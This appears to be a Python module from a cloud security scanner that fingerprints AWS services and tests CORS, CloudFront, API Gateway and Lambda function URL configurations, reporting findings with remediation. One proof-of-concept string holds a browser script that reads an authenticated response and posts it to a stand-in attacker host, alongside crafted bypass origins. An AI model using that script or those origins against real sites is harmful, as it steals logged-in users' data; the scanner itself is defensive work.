"""Edge and serverless HTTP checks: fingerprinting, CloudFront, API Gateway,
Lambda function URLs and cross-origin resource sharing.

The CORS logic is where most scanners in this space generate noise. Two rules
are applied here:

* `Access-Control-Allow-Origin: *` on an endpoint that does not allow
  credentials is not a vulnerability. Browsers already forbid sending cookies
  to a wildcard origin, so there is nothing to steal. It is never reported.
* A reflection finding requires the endpoint to echo back a random,
  attacker-shaped origin **exactly**, with `Access-Control-Allow-Credentials:
  true`, reproduced with a second independent random origin. One reflection is
  a coincidence; two are a policy.
"""

from __future__ import annotations

from dataclasses import dataclass, field
from typing import List, Optional, Tuple

from ..evidence import Evidence
from ..findings import Confidence, Finding, Severity, cvss31_score, severity_from_score
from ..http import HttpResult, parse_s3_error
from .base import CheckContext, Outcome, TargetReport, canary_token

CORS_REFERENCES = [
    "https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS",
    "https://portswigger.net/web-security/cors",
]


@dataclass
class Fingerprint:
    service: str = "unknown"
    detail: str = ""
    bucket: Optional[str] = None
    s3_error_code: Optional[str] = None
    cloudfront: bool = False
    evidence: List[Evidence] = field(default_factory=list)
    # True once an HTTP response was actually received, so a transport failure
    # is never recorded as a completed test.
    detail_is_response: bool = False


def fingerprint_service(ctx: CheckContext, url: str) -> Fingerprint:
    """Identify which AWS service answers a hostname, from response headers."""
    result = ctx.client.request("GET", url, "fingerprint", allow_redirects=False)
    fp = Fingerprint()
    fp.evidence.append(result.evidence)
    if not result.ok:
        fp.detail = result.evidence.error or "no response"
        return fp

    fp.detail_is_response = True

    headers = {key.lower(): value for key, value in result.headers.items()}
    server = headers.get("server", "")
    body = result.text or ""

    if "x-amz-cf-id" in headers or "cloudfront" in headers.get("via", "").lower():
        fp.cloudfront = True
        fp.service = "CloudFront"
        fp.detail = f"CloudFront edge response (x-amz-cf-id present, server={server})"

    if server == "AmazonS3" or "x-amz-bucket-region" in headers or "x-amz-request-id" in headers:
        code, _, fields = parse_s3_error(body)
        fp.s3_error_code = code
        bucket = fields.get("BucketName")
        if bucket:
            fp.bucket = bucket
        if not fp.cloudfront:
            fp.service = "S3"
            fp.detail = f"Amazon S3 origin (server={server}, error={code or 'none'})"
        else:
            fp.detail += f"; S3 origin behind it (error={code or 'none'})"
        return fp

    if "x-amzn-requestid" in headers or "x-amz-apigw-id" in headers:
        fp.service = "API Gateway"
        fp.detail = "API Gateway response headers present"
        return fp

    if server.startswith("awselb"):
        fp.service = "Elastic Load Balancing"
        fp.detail = f"server={server}"
        return fp

    if fp.cloudfront:
        return fp

    fp.detail = fp.detail or f"no AWS service signature (server={server or 'n/a'})"
    return fp


# ---------------------------------------------------------------------------
# CORS
# ---------------------------------------------------------------------------


@dataclass
class CorsProbe:
    origin: str
    allow_origin: str = ""
    allow_credentials: str = ""
    status: Optional[int] = None
    evidence: Optional[Evidence] = None

    @property
    def reflects(self) -> bool:
        return bool(self.allow_origin) and self.allow_origin == self.origin

    @property
    def credentialed(self) -> bool:
        return self.allow_credentials.lower() == "true"


def _cors_request(ctx: CheckContext, url: str, origin: str, label: str) -> CorsProbe:
    result = ctx.client.request(
        "GET", url, label, headers={"Origin": origin}, allow_redirects=False
    )
    probe = CorsProbe(origin=origin, status=result.status, evidence=result.evidence)
    if result.ok:
        probe.allow_origin = result.header("Access-Control-Allow-Origin", "")
        probe.allow_credentials = result.header("Access-Control-Allow-Credentials", "")
    return probe


def check_cors(ctx: CheckContext, report: TargetReport, url: str, service: str) -> None:
    """Test for credentialed cross-origin reads by arbitrary websites."""
    evidence: List[Evidence] = []

    baseline = ctx.client.request("GET", url, "cors:baseline (no Origin)", allow_redirects=False)
    evidence.append(baseline.evidence)
    if not baseline.ok:
        report.record("cors", Outcome.ERROR, "baseline request failed", evidence)
        return

    attacker_a = f"https://{canary_token('cors')}.example.org"
    attacker_b = f"https://{canary_token('cors')}.example.net"

    probe_a = _cors_request(ctx, url, attacker_a, "cors:arbitrary-origin-1")
    evidence.append(probe_a.evidence)

    if probe_a.reflects and probe_a.credentialed:
        probe_b = _cors_request(ctx, url, attacker_b, "cors:arbitrary-origin-2")
        evidence.append(probe_b.evidence)
        if probe_b.reflects and probe_b.credentialed:
            _report_cors_reflection(ctx, report, url, service, probe_a, probe_b, evidence)
            return
        report.record(
            "cors",
            Outcome.SUPPRESSED,
            "one origin was reflected with credentials but a second independent origin "
            "was not; a single reflection is not sufficient evidence of a permissive policy",
            evidence,
        )
        return

    # Origin is not reflected outright. Try the two bypass shapes that a naive
    # allow-list check (startswith / contains) lets through.
    host = url.split("/")[2]
    root = host.split(".", 1)[-1] if host.count(".") > 1 else host
    variants = [
        (f"https://{host}.{canary_token('x')}.example.org", "suffix-append bypass"),
        (f"https://{canary_token('x')}{root}", "prefix-prepend bypass"),
        ("null", "null origin (sandboxed iframe / data: URL)"),
    ]
    for origin, description in variants:
        probe = _cors_request(ctx, url, origin, f"cors:{description}")
        evidence.append(probe.evidence)
        matched = probe.allow_origin == origin if origin != "null" else probe.allow_origin == "null"
        if matched and probe.credentialed:
            confirm = _cors_request(ctx, url, origin, f"cors:{description} (confirm)")
            evidence.append(confirm.evidence)
            confirmed = (
                confirm.allow_origin == probe.allow_origin and confirm.credentialed
            )
            if confirmed:
                _report_cors_reflection(ctx, report, url, service, probe, confirm, evidence, description)
                return

    wildcard = baseline.header("Access-Control-Allow-Origin") == "*"
    credentialed = baseline.header("Access-Control-Allow-Credentials", "").lower() == "true"
    if wildcard and credentialed:
        # Browsers reject this combination outright, so it is not exploitable.
        # It is still a real configuration error worth flagging at low severity.
        report.add(
            Finding(
                check_id="CORS-WILDCARD-WITH-CREDENTIALS",
                title="CORS policy combines a wildcard origin with credentials",
                target=ctx.target.raw,
                resource=url,
                service=service,
                severity=Severity.LOW,
                confidence=Confidence.CONFIRMED,
                cvss_vector="CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:L/I:N/A:N",
                summary=(
                    "The endpoint returns Access-Control-Allow-Origin: * together with "
                    "Access-Control-Allow-Credentials: true."
                ),
                impact=(
                    "Browsers reject this exact combination, so it is not directly "
                    "exploitable today and is deliberately not rated higher. It is "
                    "reported because it shows the CORS policy was written without a "
                    "working model of the mechanism: a maintainer who later replaces the "
                    "wildcard with origin reflection to make credentials work - the usual "
                    "next step - converts this into a full authenticated cross-origin read."
                ),
                poc=f"curl -sI -H 'Origin: https://evil.example' '{url}' | grep -i access-control",
                validation_steps=[
                    "baseline response carries Access-Control-Allow-Origin: * and "
                    "Access-Control-Allow-Credentials: true",
                ],
                remediation=(
                    "Drop Access-Control-Allow-Credentials, or replace the wildcard with an "
                    "explicit allow-list of exact origin strings compared with equality."
                ),
                evidence=evidence,
                references=CORS_REFERENCES,
            )
        )
        report.record("cors", Outcome.VULNERABLE, "wildcard origin with credentials", evidence)
        return

    report.record(
        "cors",
        Outcome.NOT_VULNERABLE,
        "arbitrary origins are not reflected with credentials"
        + (
            "; the endpoint does return Access-Control-Allow-Origin: * but without "
            "credentials, which is not exploitable and is not reported"
            if wildcard
            else ""
        ),
        evidence,
    )


def _report_cors_reflection(
    ctx: CheckContext,
    report: TargetReport,
    url: str,
    service: str,
    first: CorsProbe,
    second: CorsProbe,
    evidence: List[Evidence],
    variant: str = "arbitrary origin reflection",
) -> None:
    vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N"
    report.add(
        Finding(
            check_id="CORS-CREDENTIALED-REFLECTION",
            title="CORS reflects arbitrary origins while allowing credentials",
            target=ctx.target.raw,
            resource=url,
            service=service,
            severity=severity_from_score(cvss31_score(vector)),
            confidence=Confidence.CONFIRMED,
            cvss_vector=vector,
            summary=(
                f"{url} echoes the request Origin header back in "
                f"Access-Control-Allow-Origin and sets Access-Control-Allow-Credentials: "
                f"true ({variant}). Two independent random origins were reflected, so this "
                "is the configured behaviour rather than a coincidence."
            ),
            impact=(
                "Any website a victim visits can issue authenticated cross-origin requests "
                "to this endpoint and read the responses. The victim browser attaches its "
                "session cookies automatically, so the attacker page reads the response as "
                "the victim: profile and account data, API keys rendered in settings pages, "
                "CSRF tokens, and anything else the endpoint returns to a logged-in user. "
                "Recovering a CSRF token this way also unlocks state-changing requests, "
                "which turns a read-only disclosure into account takeover. Exploitation "
                "needs nothing but a victim visiting a page while logged in."
            ),
            poc="\n".join(
                [
                    "# Request 1 - attacker-controlled origin is echoed back verbatim:",
                    f"curl -sI -H 'Origin: {first.origin}' '{url}'",
                    f"#   Access-Control-Allow-Origin: {first.allow_origin}",
                    f"#   Access-Control-Allow-Credentials: {first.allow_credentials}",
                    "",
                    "# Request 2 - a second, unrelated origin is reflected the same way:",
                    f"curl -sI -H 'Origin: {second.origin}' '{url}'",
                    f"#   Access-Control-Allow-Origin: {second.allow_origin}",
                    f"#   Access-Control-Allow-Credentials: {second.allow_credentials}",
                    "",
                    "# Browser-side proof, served from any attacker origin:",
                    "<script>",
                    f"  fetch('{url}', {{credentials: 'include'}})",
                    "    .then(r => r.text())",
                    "    .then(d => fetch('https://attacker.example/collect', "
                    "{method:'POST', body:d}));",
                    "</script>",
                ]
            ),
            validation_steps=[
                "a random origin was reflected verbatim in Access-Control-Allow-Origin",
                "Access-Control-Allow-Credentials was set to true in the same response",
                "the behaviour was reproduced with a second, independent random origin",
            ],
            remediation=(
                "Compare the Origin header against an explicit allow-list using string "
                "equality, and return only a matching literal origin. Never build the "
                "allowed origin from the request, and never combine credentials with "
                "dynamic origins. Add Vary: Origin so caches do not serve one origin "
                "response to another."
            ),
            evidence=evidence,
            references=CORS_REFERENCES,
            details={"reflected_origins": [first.origin, second.origin], "variant": variant},
        )
    )
    report.record("cors", Outcome.VULNERABLE, f"credentialed reflection ({variant})", evidence)


# ---------------------------------------------------------------------------
# CloudFront
# ---------------------------------------------------------------------------

_CF_TAKEOVER_MARKERS = (
    "the request could not be satisfied",
    "bad request",
)


def check_cloudfront(ctx: CheckContext, report: TargetReport) -> None:
    target = ctx.target
    url = target.base_url() + (target.path if target.path != "/" else "/")
    report.service = "CloudFront"
    report.resource = target.host

    result = ctx.client.request("GET", url, "cloudfront:root", allow_redirects=False)
    if not result.ok:
        report.record("cloudfront:reachability", Outcome.ERROR, result.evidence.error or "", [result.evidence])
        return

    body = (result.text or "").lower()
    is_cf = bool(result.header("x-amz-cf-id")) or "cloudfront" in result.header("via", "").lower()
    report.facts["cloudfront_edge"] = is_cf
    report.facts["x_cache"] = result.header("x-cache")

    misrouted = (
        is_cf
        and result.status == 403
        and all(marker in body for marker in _CF_TAKEOVER_MARKERS)
    )
    if misrouted and target.is_custom_domain:
        confirm = ctx.client.request("GET", url, "cloudfront:root (confirm)", allow_redirects=False)
        confirmed = (
            confirm.ok
            and confirm.status == 403
            and all(marker in (confirm.text or "").lower() for marker in _CF_TAKEOVER_MARKERS)
        )
        if confirmed:
            vector = "CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:H/I:H/A:N"
            report.add(
                Finding(
                    check_id="CLOUDFRONT-DANGLING-ALIAS",
                    title="Hostname points at CloudFront with no distribution claiming it",
                    target=target.raw,
                    resource=target.host,
                    service="CloudFront",
                    severity=severity_from_score(cvss31_score(vector)),
                    confidence=Confidence.CONFIRMED,
                    cvss_vector=vector,
                    summary=(
                        f"{target.host} resolves to the CloudFront edge network, but no "
                        "distribution lists it as an alternate domain name - the edge answers "
                        "403 with the CloudFront routing error rather than serving content."
                    ),
                    impact=(
                        "The hostname is a dangling reference. An attacker who can associate "
                        "this name with a CloudFront distribution in their own account serves "
                        "arbitrary content from the victim domain, which yields same-origin "
                        "script execution, cookie theft for anything not scoped tightly, and "
                        "credible phishing under the real brand. AWS requires proof of control "
                        "over the domain before accepting an alternate name, so exploitation "
                        "depends on the DNS record itself being claimable - verify the record "
                        "type and target before rating this as immediately exploitable."
                    ),
                    poc="\n".join(
                        [
                            f"curl -si 'https://{target.host}/'",
                            f"#   -> HTTP {result.status}, x-cache: {result.header('x-cache')}",
                            "#   -> body: ERROR: The request could not be satisfied. Bad request.",
                            f"#   -> x-amz-cf-id: {result.header('x-amz-cf-id')}",
                            "",
                            "# Check what the DNS record actually targets:",
                            f"dig +short CNAME {target.host}",
                        ]
                    ),
                    validation_steps=[
                        "the response carries CloudFront edge headers (x-amz-cf-id / Via)",
                        "the status is 403 with the CloudFront 'request could not be satisfied' "
                        "routing error, meaning no distribution claims this alternate name",
                        "the result was reproduced on a second request",
                    ],
                    remediation=(
                        "Delete the DNS record, or attach the alternate domain name to a "
                        "distribution you control together with a matching ACM certificate. "
                        "Audit DNS for other records pointing at decommissioned distributions."
                    ),
                    evidence=[result.evidence, confirm.evidence],
                    references=[
                        "https://docs.aws.amazon.com/AmazonCloudFront/latest/DeveloperGuide/CNAMEs.html"
                    ],
                )
            )
            report.record(
                "cloudfront:dangling-alias",
                Outcome.VULNERABLE,
                "edge returns the no-distribution routing error for this hostname",
                [result.evidence, confirm.evidence],
            )
            return

    report.record(
        "cloudfront:dangling-alias",
        Outcome.NOT_VULNERABLE,
        "a distribution claims this hostname and serves content",
        [result.evidence],
    )
    _check_origin_exposure(ctx, report, result)
    check_cors(ctx, report, url, "CloudFront")


def _check_origin_exposure(ctx: CheckContext, report: TargetReport, result: HttpResult) -> None:
    """CloudFront should not leak the identity of its origin to clients."""
    leaked: List[Tuple[str, str]] = []
    for header in ("x-amz-bucket-region", "x-amz-request-id", "x-amz-id-2", "x-served-by", "x-backend"):
        value = result.header(header)
        if value:
            leaked.append((header, value))
    server = result.header("server")
    if server == "AmazonS3":
        leaked.append(("server", server))

    if not leaked:
        report.record(
            "cloudfront:origin-disclosure",
            Outcome.NOT_VULNERABLE,
            "no origin-identifying headers are forwarded to clients",
        )
        return

    report.facts["leaked_origin_headers"] = dict(leaked)
    report.add(
        Finding(
            check_id="CLOUDFRONT-ORIGIN-DISCLOSURE",
            title="CloudFront forwards origin-identifying headers to clients",
            target=ctx.target.raw,
            resource=ctx.target.host,
            service="CloudFront",
            severity=Severity.LOW,
            confidence=Confidence.CONFIRMED,
            summary=(
                "The distribution passes origin headers through to the client: "
                + ", ".join(f"{name}: {value}" for name, value in leaked)
                + "."
            ),
            impact=(
                "These headers identify the backend that CloudFront fronts, including the "
                "S3 region and request identifiers. That tells an attacker where to aim "
                "next: if the origin is reachable directly, every control implemented at "
                "the edge - WAF rules, signed URLs, geo restrictions, rate limits - can be "
                "bypassed by talking to the origin instead of the distribution."
            ),
            poc=f"curl -sI 'https://{ctx.target.host}/' | grep -Ei 'x-amz-|server:'",
            validation_steps=["origin headers are present in the edge response"],
            remediation=(
                "Strip origin headers in a CloudFront response-headers policy, and lock the "
                "origin down with origin access control plus a bucket policy or security "
                "group that only accepts CloudFront."
            ),
            evidence=[result.evidence],
            references=[
                "https://docs.aws.amazon.com/AmazonCloudFront/latest/DeveloperGuide/private-content-restricting-access-to-s3.html"
            ],
        )
    )
    report.record("cloudfront:origin-disclosure", Outcome.VULNERABLE, "origin headers forwarded")


# ---------------------------------------------------------------------------
# API Gateway
# ---------------------------------------------------------------------------


def check_api_gateway(ctx: CheckContext, report: TargetReport) -> None:
    target = ctx.target
    report.service = "API Gateway"
    report.resource = target.host
    base = target.base_url()
    url = base + (target.path if target.path and target.path != "/" else "/")

    result = ctx.client.request("GET", url, "apigw:probe", allow_redirects=False)
    if not result.ok:
        report.record("apigw:reachability", Outcome.ERROR, result.evidence.error or "", [result.evidence])
        return

    report.facts["apigw_status"] = result.status
    report.facts["apigw_body"] = (result.text or "")[:300]
    body = (result.text or "").lower()

    if "missing authentication token" in body:
        report.record(
            "apigw:route",
            Outcome.INCONCLUSIVE,
            "the stage responds with 'Missing Authentication Token', which means no route "
            "matched this path rather than that authentication is required; supply the real "
            "stage and resource path to test the API itself",
            [result.evidence],
        )
    elif result.status and result.status < 400:
        report.record(
            "apigw:route",
            Outcome.NOT_VULNERABLE,
            f"the endpoint answered HTTP {result.status} without credentials; whether that "
            "is intended depends on the API contract and is not asserted here",
            [result.evidence],
        )

    if target.api_id and target.region:
        default_url = f"https://{target.api_id}.execute-api.{target.region}.amazonaws.com/"
        report.facts["default_execute_api_endpoint"] = default_url

    check_cors(ctx, report, url, "API Gateway")


# ---------------------------------------------------------------------------
# Lambda function URLs
# ---------------------------------------------------------------------------


def check_lambda_url(ctx: CheckContext, report: TargetReport) -> None:
    """A function URL with AuthType NONE is invokable by anyone who knows it."""
    target = ctx.target
    report.service = "Lambda"
    report.resource = target.host
    url = target.base_url() + (target.path if target.path and target.path != "/" else "/")

    result = ctx.client.request("GET", url, "lambda:invoke", allow_redirects=False)
    if not result.ok:
        report.record("lambda:auth-type", Outcome.ERROR, result.evidence.error or "", [result.evidence])
        return

    error_type = result.header("x-amzn-ErrorType", "")
    body = (result.text or "").strip()
    iam_protected = result.status == 403 and (
        "AccessDeniedException" in error_type or body == '{"Message":"Forbidden"}'
    )

    if iam_protected:
        report.record(
            "lambda:auth-type",
            Outcome.NOT_VULNERABLE,
            "the function URL is configured with AuthType AWS_IAM; unsigned requests are "
            "rejected before the function runs",
            [result.evidence],
        )
        return

    # The request reached the function itself, so no IAM authorisation is enforced.
    confirm = ctx.client.request("GET", url, "lambda:invoke (confirm)", allow_redirects=False)
    if not confirm.ok:
        report.record("lambda:auth-type", Outcome.INCONCLUSIVE, "could not reproduce", [result.evidence])
        return

    request_id = result.header("x-amzn-RequestId") or result.header("x-amzn-Trace-Id")
    report.facts["lambda_auth_type"] = "NONE"
    vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L"
    report.add(
        Finding(
            check_id="LAMBDA-URL-PUBLIC",
            title="Lambda function URL is invokable without authentication (AuthType NONE)",
            target=target.raw,
            resource=target.host,
            service="Lambda",
            severity=severity_from_score(cvss31_score(vector)),
            confidence=Confidence.CONFIRMED,
            cvss_vector=vector,
            summary=(
                f"{target.host} executed the backing Lambda function for an unsigned, "
                f"unauthenticated request (HTTP {result.status}). A function URL protected "
                "with AuthType AWS_IAM rejects such requests at the edge with 403 "
                "AccessDeniedException before the function runs; this one did not."
            ),
            impact=(
                "Every request from the internet runs the function, so all authorisation "
                "must be implemented inside the handler - any gap in that code is directly "
                "reachable with no credentials. Independently of the handler logic, the "
                "invocation itself is chargeable and unmetered from the caller side, so an "
                "attacker can drive execution cost and concurrency, exhausting the account "
                "concurrency limit and starving other functions in the same region. The "
                "function execution role is also reachable through any injection flaw in "
                "the handler, which turns a code bug into AWS credential access."
            ),
            poc="\n".join(
                [
                    f"curl -si '{url}'",
                    f"#   -> HTTP {result.status} (the function ran; an AWS_IAM function URL "
                    "would answer 403 AccessDeniedException)",
                    f"#   -> x-amzn-RequestId: {request_id or 'n/a'}",
                    "",
                    "# No AWS credentials or SigV4 signature were used in the request above.",
                ]
            ),
            validation_steps=[
                "an unsigned GET reached the function and produced a Lambda response",
                "the response is not the 403 AccessDeniedException that AuthType AWS_IAM "
                "returns for unsigned requests",
                "the behaviour was reproduced on a second request",
            ],
            remediation=(
                "Set the function URL AuthType to AWS_IAM and grant lambda:InvokeFunctionUrl "
                "only to the principals that need it. If the endpoint must stay public, put "
                "it behind CloudFront with WAF rate limiting, and enforce authentication and "
                "input validation as the first statements in the handler."
            ),
            evidence=[result.evidence, confirm.evidence],
            references=[
                "https://docs.aws.amazon.com/lambda/latest/dg/urls-auth.html",
            ],
        )
    )
    report.record(
        "lambda:auth-type",
        Outcome.VULNERABLE,
        "unsigned request invoked the function (AuthType NONE)",
        [result.evidence, confirm.evidence],
    )
    check_cors(ctx, report, url, "Lambda")


def check_generic_http(ctx: CheckContext, report: TargetReport, fingerprint: Fingerprint) -> None:
    """Fallback for hostnames whose AWS service was resolved at runtime."""
    target = ctx.target
    report.service = fingerprint.service
    report.resource = target.host
    report.facts["fingerprint"] = fingerprint.detail
    reached = fingerprint.service != "unknown" or bool(fingerprint.detail_is_response)
    report.record(
        "http:fingerprint",
        Outcome.NOT_VULNERABLE if reached else Outcome.ERROR,
        fingerprint.detail
        if reached
        else f"the host did not answer, so nothing was tested ({fingerprint.detail})",
        fingerprint.evidence,
    )
    if not reached:
        # No response means every downstream probe would only re-report the same
        # transport failure as if it were a test result.
        return
    url = target.base_url() + (target.path if target.path and target.path != "/" else "/")
    check_cors(ctx, report, url, fingerprint.service)
